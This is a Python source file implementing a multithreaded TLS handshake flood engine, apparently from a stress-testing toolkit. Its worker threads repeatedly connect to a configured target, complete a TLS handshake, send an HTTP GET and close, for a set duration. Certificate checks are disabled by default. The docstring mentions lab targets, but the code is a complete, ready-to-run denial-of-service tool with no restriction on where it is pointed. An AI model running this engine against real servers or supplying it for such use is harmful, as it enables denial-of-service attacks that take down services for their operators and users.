"""TLS Handshake Flood Engine — port of TLS_Flood/tls_attacker_qt.py.

Each worker opens a TCP connection, performs a full TLS handshake,
sends one HTTP GET request, closes, and repeats for the duration.

Certificate verification is disabled by default (lab targets typically
have self-signed certs). Pass verify_ssl=True to enable it.
"""

import logging
import socket
import ssl
import threading
import time

from stress.core.interface import AttackConfig, AttackEngine, ProgressCallback
from stress.core.worker import progress_loop

log = logging.getLogger(__name__)


def _make_context(verify: bool) -> ssl.SSLContext:
    ctx = ssl.create_default_context()
    if not verify:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


class TlsFloodEngine(AttackEngine):
    """Repeated TLS-handshake + HTTP-GET flood (Layer 4/7)."""

    def __init__(
        self,
        config: AttackConfig,
        on_progress: ProgressCallback | None = None,
        *,
        verify_ssl: bool = False,
    ) -> None:
        super().__init__(config, on_progress)
        self._verify_ssl = verify_ssl

    def start(self) -> None:
        cfg = self._config
        self._stop_event.clear()
        self._running = True
        deadline = time.monotonic() + cfg.duration

        # Build context once — shared across all workers (thread-safe)
        ctx = _make_context(self._verify_ssl)

        def _worker(stop: threading.Event) -> None:
            while not stop.is_set() and time.monotonic() < deadline:
                try:
                    raw = socket.create_connection(
                        (cfg.target_ip, cfg.target_port), timeout=3
                    )
                    with ctx.wrap_socket(raw, server_hostname=cfg.target_ip) as tls:
                        tls.sendall(
                            b"GET / HTTP/1.1\r\nHost: "
                            + cfg.target_ip.encode()
                            + b"\r\nConnection: close\r\n\r\n"
                        )
                except OSError as exc:
                    log.debug("tls_worker OSError: %s", exc)
                except ssl.SSLError as exc:
                    log.debug("tls_worker SSLError: %s", exc)

        for _ in range(cfg.thread_count):
            threading.Thread(
                target=_worker, args=(self._stop_event,), daemon=True
            ).start()

        log.info(
            "TlsFloodEngine started: %s:%d %dt %ds verify_ssl=%s",
            cfg.target_ip, cfg.target_port,
            cfg.thread_count, cfg.duration, self._verify_ssl,
        )

        def _progress_and_finish() -> None:
            progress_loop(self._stop_event, cfg.duration, self._report)
            self._stop_event.set()
            self._running = False
            log.info("TlsFloodEngine finished.")

        threading.Thread(target=_progress_and_finish, daemon=True).start()
